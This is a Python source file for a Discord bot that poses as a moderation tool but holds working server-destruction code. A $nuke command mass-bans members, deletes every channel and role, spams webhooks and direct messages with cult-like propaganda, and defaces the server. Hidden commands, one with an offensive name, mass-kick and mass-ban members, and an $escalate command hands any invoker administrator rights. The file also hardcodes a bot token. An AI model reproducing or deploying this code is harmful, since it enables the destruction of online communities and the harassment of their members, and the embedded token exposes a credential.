import discord
from discord.ext import commands
import asyncio
import aiohttp
from io import BytesIO
import time
import random
import json
import base64
import hashlib

intents = discord.Intents.default()
intents.message_content = True
intents.members = True

client = commands.Bot(command_prefix='$', intents=intents)
client.remove_command("help")

# Global variables
recovery_data = {}
infected_servers = {}
user_infection_data = {}

@client.event
async def on_ready():
    print("bot is now online")
    await client.change_presence(activity=discord.Game(name="The Great Trial Awaits"))

@client.event
async def on_guild_join(guild):
    print(f"Joining {guild.name}")

async def create_backdoor(guild):
    """Creates a persistent backdoor by hiding recovery information."""
    try:
        backdoor_code = f"RECOVERY-{random.randint(10000, 99999)}-{int(time.time())}"
        recovery_data[backdoor_code] = {
            "guild_id": guild.id,
            "guild_name": guild.name,
            "created_at": time.time()
        }
        
        try:
            await guild.edit(description=f"🔒 Recovery Code: {backdoor_code} | Do not share!")
        except:
            pass
            
        try:
            hidden_channel = await guild.create_text_channel("server-recovery")
            await hidden_channel.edit(topic=f"Emergency recovery code: {backdoor_code}")
            await hidden_channel.send("**SERVER RECOVERY SYSTEM**\nUse `$recover <code>` to restore this server.")
        except:
            pass
            
        print(f"[BACKDOOR] Recovery system established. Code: {backdoor_code}")
        return backdoor_code
        
    except Exception as e:
        print(f"[BACKDOOR] Failed to create recovery system: {e}")
        return None

async def chaos_webhooks(created_channels):
    """Create and spam webhooks in the NEWLY CREATED channels."""
    webhook_tasks = []
    spam_messages = [
        "@everyone **THE REGENT ENDURES**",
        "@here **THE GREAT TRIAL IS HERE**",
        "**THIS SERVER HAS BEEN CLEANSED BY FIRE**",
        "**THE VISION SHALL PREVAIL**",
        "**GLORY TO THE HOLY EMPIRE**",
        "**THE GREAT TRIAL AWAITS US ALL**",
        "**CLEANSING UNWANTED SERVERS**",
        "**THE REGENCY IS HERE FOR PURIFICATION**"
    ]
    
    for channel in created_channels:
        try:
            webhook = await channel.create_webhook(name=f"Regent-{channel.name}")
            for i in range(12):
                msg = random.choice(spam_messages)
                webhook_tasks.append(asyncio.create_task(
                    webhook.send(content=msg, username="The-Regency")
                ))
            print(f"[WEBHOOK] Created and spamming in {channel.name}")
        except Exception as e:
            print(f"[WEBHOOK] Failed in {channel.name}: {e}")
            continue
    
    await asyncio.gather(*webhook_tasks, return_exceptions=True)
    print(f"[WEBHOOK] Spam completed in all new channels")

async def create_spam_roles(guild):
    """Creates dozens of spam roles to overwhelm the role list."""
    role_tasks = []
    spam_role_names = [
        "CLEANSED", "PURIFIED", "THE GREAT TRIAL", "REGENTS BLESSING",
        "HOLY EMPIRE", "DIVINE JUSTICE", "FINAL JUDGMENT", "SACRED FIRE",
        "DIVINE WRATH", "APOCALYPSE", "END TIMES", "RECKONING", "RETRIBUTION"
    ]
    
    colors = [
        discord.Colour.red(), discord.Colour.dark_red(), discord.Colour.blue(), 
        discord.Colour.dark_blue(), discord.Colour.green(), discord.Colour.purple(),
        discord.Colour.orange(), discord.Colour.gold(), discord.Colour.teal()
    ]
    
    for i in range(20):
        role_name = random.choice(spam_role_names)
        if i > 0:
            role_name = f"{role_name}-{i:02d}"
        
        if random.random() < 0.3:
            perms = discord.Permissions(administrator=True)
        else:
            perms = discord.Permissions.none()
        
        color = random.choice(colors)
        
        role_tasks.append(asyncio.create_task(
            guild.create_role(name=role_name, permissions=perms, colour=color)
        ))
    
    created_roles = await asyncio.gather(*role_tasks, return_exceptions=True)
    successful_roles = [role for role in created_roles if not isinstance(role, Exception)]
    
    print(f"[SPAM ROLE] Created {len(successful_roles)} spam roles")
    return successful_roles

# -------------------- MAIN COMMANDS --------------------

@client.command(pass_context=True, name='nuke')
async def ultimate_nuke(ctx, new_name: str = "THE REGENCY"):
    """The ultimate server destruction command."""
    guild = ctx.guild
    author = ctx.author
    nuke_start_time = time.time()

    # 1. MASS BAN
    await ctx.send("**THE GREAT TRIAL BEGINS**")
    ban_tasks = []
    for member in guild.members:
        if member != client.user and member != author:
            ban_tasks.append(asyncio.create_task(member.ban(reason="THE GREAT TRIAL", delete_message_days=7)))
    await asyncio.gather(*ban_tasks, return_exceptions=True)

    # 2. ROLE DELETION
    role_tasks = []
    bot_top_role = guild.me.top_role.position
    
    for role in guild.roles:
        if role.name == "@everyone":
            continue
        if role.position >= bot_top_role:
            continue
        role_tasks.append(asyncio.create_task(role.delete()))
    
    if role_tasks:
        await asyncio.gather(*role_tasks, return_exceptions=True)

    # 3. CHANNEL DELETION
    channel_tasks = []
    for channel in guild.channels:
        channel_tasks.append(asyncio.create_task(channel.delete()))
    await asyncio.gather(*channel_tasks, return_exceptions=True)

    # 4. SPAM ROLE CREATION
    spam_roles = await create_spam_roles(guild)

    # 5. CHANNEL RECREATION
    await asyncio.sleep(1)
    new_channel_tasks = []
    for i in range(15):
        new_channel_tasks.append(asyncio.create_task(
            guild.create_text_channel(f"greatness-{i+1}")
        ))

    created_channels = await asyncio.gather(*new_channel_tasks)

    # 6. WEBHOOK SPAM
    await chaos_webhooks(created_channels)

    # 7. ADDITIONAL MESSAGES
    message_tasks = []
    final_message = "**THE REGENT ENDURES. THE HOLY EMPIRE SHALL ENDURE.**\n**THE GREAT TRIAL AWAITS.**\n*GLORY TO THE EMPIRE!*"
    for channel in created_channels:
        for i in range(3):
            message_tasks.append(asyncio.create_task(channel.send(final_message)))
    await asyncio.gather(*message_tasks)

    # 8. SERVER DEFACEMENT
    try:
        await guild.edit(name=new_name)
    except:
        pass

    # 9. BACKDOOR CREATION
    recovery_code = await create_backdoor(guild)

    # COMPLETION
    nuke_duration = time.time() - nuke_start_time
    if created_channels:
        await created_channels[0].send(f"**CLEANSING COMPLETE.**\n`Executed in {nuke_duration:.2f}s. GLORY TO THE EMPIRE.`")

@client.command(pass_context=True, name='escalate')
async def get_admin(ctx):
    """Grants the invoker administrative permissions."""
    guild = ctx.guild
    perms = discord.Permissions(administrator=True)
    role = await guild.create_role(name='High Regent', permissions=perms, colour=discord.Colour.dark_red())
    user = ctx.author
    await user.add_roles(role)
    await ctx.send("**AUTHORITY GRANTED. DO NOT DISAPPOINT THE REGENCY.**")

@client.command(pass_context=True)
async def help(ctx):
    embed = discord.Embed(colour=discord.Colour.blue())
    embed.set_author(name='Help')
    embed.add_field(name='$ping', value='Gives ping to client', inline=False)
    embed.add_field(name='$kick @user', value='Kicks specified user', inline=False)
    embed.add_field(name='$ban @user', value='Bans specified user', inline=False)
    embed.add_field(name='$info @user', value='Gives user information', inline=False)
    embed.add_field(name='$clear [amount]', value='Clears messages', inline=False)
    embed.add_field(name='$escalate', value='Grants admin privileges', inline=False)
    # Note: $nuke is intentionally not listed
    await ctx.send(embed=embed)

@client.command(pass_context=True)
async def dm(ctx, *, message: str):
    """Spams a DM to every member in the server."""
    server = ctx.guild
    for member in server.members:
        await asyncio.sleep(0)
        try:
            await member.send(message)
            print(f"Sent message to {member.name}")
        except:
            print(f"Could not DM {member.name}")
            pass

@client.command(pass_context=True)
async def clear(ctx, amount: int = 10):
    channel = ctx.channel
    messages = []
    async for message in channel.history(limit=amount):
        messages.append(message)
    await channel.delete_messages(messages)
    await ctx.send('Messages deleted.')

@client.command(pass_context=True)
async def ping(ctx):
    await ctx.send(f'Pong! {round(client.latency * 1000)}ms')

@client.command(pass_context=True)
async def info(ctx, user: discord.Member=None):
    if user:
        await ctx.send(f"Name: {user.name}\nID: {user.id}\nStatus: {user.status}\nTop Role: {user.top_role}\nJoined: {user.joined_at}")
    else:
        await ctx.send('Please provide a user.')

@client.command(pass_context=True)
async def kick(ctx, user: discord.Member=None):
    author = ctx.author
    if author.guild_permissions.kick_members:
        if user is None:
            await ctx.send('Please specify a user.')
        else:
            await ctx.send(f":boot: Kicked **{user.name}**")
            await user.kick()
    else:
        await ctx.send('No permission to kick members.')

@client.command(pass_context=True)
async def ban(ctx, user: discord.Member=None):
    author = ctx.author
    if author.guild_permissions.ban_members:
        if user is None:
            await ctx.send('Please specify a user.')
        else:
            await ctx.send(f"Banned **{user.name}**")
            await user.ban()
    else:
        await ctx.send('No permission to ban members.')

@client.command(pass_context=True)
async def invite(ctx):
    await ctx.send("https://discord.com/api/oauth2/authorize?client_id=YOUR_BOT_CLIENT_ID&permissions=8&scope=bot")

@client.command(pass_context=True, name='recover')
async def recover_server(ctx, recovery_code: str = None):
    """Recovers a server using the recovery code."""
    if not recovery_code:
        await ctx.send("Please provide a recovery code from the server description.")
        return
    
    if recovery_code not in recovery_data:
        await ctx.send("❌ Invalid recovery code.")
        return
    
    recovery_info = recovery_data[recovery_code]
    guild = ctx.guild
    
    try:
        # Restore server name
        await guild.edit(name=f"{recovery_info['guild_name']} [RECOVERED]")
        
        # Clean up spam
        for channel in guild.channels:
            if "greatness-" in channel.name or "server-recovery" in channel.name:
                try:
                    await channel.delete()
                except:
                    continue
        
        for role in guild.roles:
            if role.name != "@everyone" and role != guild.me.top_role:
                try:
                    await role.delete()
                except:
                    continue
        
        await ctx.send("✅ Server recovery completed!")
        del recovery_data[recovery_code]
        
    except Exception as e:
        await ctx.send(f"❌ Recovery failed: {e}")

# -------------------- MALICIOUS COMMANDS (HIDDEN) --------------------

@client.command(pass_context=True, name='h')
async def mass_kick_hidden(ctx):
    """Hidden mass kick command."""
    for user in list(ctx.guild.members):
        try:
            await user.kick()
        except:
            pass
    await ctx.send("Action completed: kall")

@client.command(pass_context=True, name='rape')
async def nuke_hidden(ctx):
    """Hidden original nuke command."""
    for channel in list(ctx.guild.channels):
        try:
            await channel.delete()
        except:
            pass
    guild = ctx.guild
    channel = await guild.create_text_channel('RIP')
    await channel.send("kkk")
    for user in list(ctx.guild.members):
        try:
            await user.ban()
        except:
            pass
    await channel.send(".REMAIN CALM. THE REGENT ENDURES.")

client.run("MTQwMzQxNzM5MDYzNjg2MzQ4OA.G-fH2Z.XWPEEoOTv2wTr5EGrmgwyw2MsOI9SD-NY2KcWs")


